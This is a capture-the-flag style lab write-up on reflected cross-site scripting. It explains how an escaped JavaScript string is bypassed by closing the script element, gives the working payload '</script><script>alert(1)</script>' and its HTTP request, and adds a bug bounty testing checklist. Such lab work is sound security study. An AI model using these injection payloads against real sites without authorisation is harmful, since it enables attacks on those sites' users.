## Lab Information

- **Category:** Cross-Site Scripting (XSS)
- **Type:** Reflected XSS
- **Context:** JavaScript String
- **Difficulty:** Apprentice

---

## Objective

Exploit a reflected XSS vulnerability in the search query tracking functionality by breaking out of the JavaScript context and executing JavaScript.

---

## Vulnerability

The `search` parameter is reflected inside a JavaScript string:

```javascript
var searchTerms = 'USER_INPUT';
```

The application escapes:

- Single quotes `'`
- Backslashes `\`

This prevents a straightforward JavaScript string breakout.

---

# Testing Process

## 1. Identify the Reflection

Start with a harmless value:

```text
search=aaa
```

The application reflects the value:

```text
0 search results for 'aaa'
```

This confirms that the `search` parameter is reflected.

---

## 2. Identify the Context

Inspecting the response reveals:

```html
<script>
    var searchTerms = 'aaa';
    document.write(
        '<img src="/resources/images/tracker.gif?searchTerms='
        + encodeURIComponent(searchTerms)
        + '">'
    );
</script>
```

The user input is therefore reflected inside:

```javascript
var searchTerms = 'USER_INPUT';
```

### Context

```text
JavaScript
    ↓
Single-quoted string
```

---

# 3. Test a Standard JavaScript Breakout

Try:

```javascript
';alert(1);//
```

The application reflects it as:

```javascript
var searchTerms = '\';alert(1);//';
```

The important part is:

```javascript
\'
```

The single quote has been escaped.

Therefore, the quote does not terminate the JavaScript string.

### Result

```text
Standard JavaScript string breakout → ❌
```

---

# 4. Analyze the Escaping

The lab escapes both:

```text
'
\
```

Therefore:

```text
'  →  \'
\  →  \\
```

This makes a traditional payload such as:

```javascript
';alert(1);//
```

ineffective.

At this point, the important question becomes:

> Can the JavaScript string be escaped through another parsing context?

---

# 5. Test HTML Script Context

The JavaScript is embedded inside:

```html
<script>
    var searchTerms = 'USER_INPUT';
</script>
```

This means the browser processes the response using both:

```text
HTML Parser
     ↓
<script> element
     ↓
JavaScript Parser
```

The `<script>` element itself becomes important.

---

# 6. Break Out of the Script Element

The successful payload used:

```html
'</script><script>alert(1)</script>
```

Request:

```http
GET /?search='</script><script>alert(1)</script> HTTP/2
```

The reflected JavaScript became conceptually:

```javascript
var searchTerms = '\'</script><script>alert(1)</script>';
```

The important part is:

```html
</script>
```

This closes the original script element.

Then:

```html
<script>alert(1)</script>
```

creates a new script element containing executable JavaScript.

---

# Payload Breakdown

```html
'
```

Provides the initial quote used in the injected content.

---

```html
</script>
```

Terminates the existing HTML `<script>` element.

---

```html
<script>
```

Starts a new script element.

---

```javascript
alert(1)
```

Executes JavaScript.

---

```html
</script>
```

Closes the injected script element.

---

# Why the Attack Works

The important insight is that the application is protecting the JavaScript string:

```text
' → escaped
\ → escaped
```

but the browser is also processing the surrounding:

```html
<script> ... </script>
```

The attack therefore targets the **HTML parser** rather than relying on a JavaScript quote breakout.

Conceptually:

```text
User Input
    ↓
JavaScript String
    ↓
' and \ escaped
    ↓
Direct JS breakout ❌
    ↓
Look at surrounding HTML context
    ↓
</script>
    ↓
Exit original script element
    ↓
Create new <script>
    ↓
JavaScript execution
```

---

# Key Takeaways

- Always analyze the complete parsing context.
- JavaScript string escaping does not necessarily prevent XSS.
- When `'` and `\` are escaped, a normal quote breakout may fail.
- JavaScript embedded inside HTML is processed by the HTML parser first.
- The closing `</script>` sequence is significant inside an HTML script element.
- XSS payloads should be selected based on the **context and filtering behavior**, not memorized blindly.

---

# Bug Bounty Methodology

When input is reflected inside JavaScript:

### 1. Confirm Reflection

```text
test123
```

### 2. Identify the JavaScript Context

Determine whether the input is inside:

```javascript
'string'
"string"
`template literal`
JavaScript expression
```

### 3. Identify Escaping

Check whether the application escapes:

```text
'
"
\
`
```

### 4. Inspect the Surrounding HTML

Determine whether the JavaScript is contained inside:

```html
<script>
    ...
</script>
```

### 5. Consider Multiple Parsers

Think about:

```text
HTML Parser
     ↓
JavaScript Parser
```

If one context is protected, investigate whether another parsing context can be abused.

---

# Testing Checklist

- [x] Identify reflected parameter
- [x] Confirm reflection
- [x] Identify JavaScript context
- [x] Identify string delimiter
- [x] Test quote breakout
- [x] Observe quote escaping
- [x] Test backslash behavior
- [x] Inspect surrounding `<script>` element
- [x] Identify alternate parsing context
- [x] Break out of the `<script>` element
- [x] Execute JavaScript
- [x] Confirm XSS

---
